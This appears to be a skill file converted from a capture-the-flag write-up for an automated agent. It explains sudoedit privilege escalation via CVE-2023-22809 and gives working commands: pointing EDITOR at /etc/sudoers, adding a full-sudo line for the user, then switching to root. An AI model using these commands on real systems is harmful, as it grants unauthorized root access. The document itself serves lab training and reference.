---
id: challenge-sudoedit-privilege-escalation-0a2676
name: sudoedit privilege escalation
description: If we can execute sudoedit command as root, we might be able to escalate the privileges with some version.
category: pwn
triggers: [sudoedit privilege escalation, general, unknown, sudoedit, privilege, escalation]
tools: [john]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-a6e8be6083b1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudoedit privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-a6e8be6083b1.json` (`TECH-83D6F92E8F2CF49B`)
**Source validation:** `imported`

## When to use

- sudoedit privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

If we can execute sudoedit command as root, we might be able to escalate the privileges with some version.

```bash
sudo -l

(root) sudoedit /opt/example.txt
```

### 2. Exploitation ([CVE-2023-22809](https://www.synacktiv.com/sites/default/files/2023-01/sudo-CVE-2023-22809.pdf))

In vim editor, add the following line in /etc/sudoers. Assume the current username is “john” After that, we can escalate to root privilege.

```bash
export EDITOR="vim -- /etc/sudoers"
sudoedit /opt/example.txt
```

### 3. Exploitation ([CVE-2023-22809](https://www.synacktiv.com/sites/default/files/2023-01/sudo-CVE-2023-22809.pdf)) (command 2)

In vim editor, add the following line in /etc/sudoers. Assume the current username is “john” After that, we can escalate to root privilege.

```bash
john ALL=(ALL:ALL) ALL
```

### 4. Exploitation ([CVE-2023-22809](https://www.synacktiv.com/sites/default/files/2023-01/sudo-CVE-2023-22809.pdf)) (command 3)

In vim editor, add the following line in /etc/sudoers. Assume the current username is “john” After that, we can escalate to root privilege.

```bash
sudo su root
```

## Placeholders to review

`EDITOR`, `ALL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
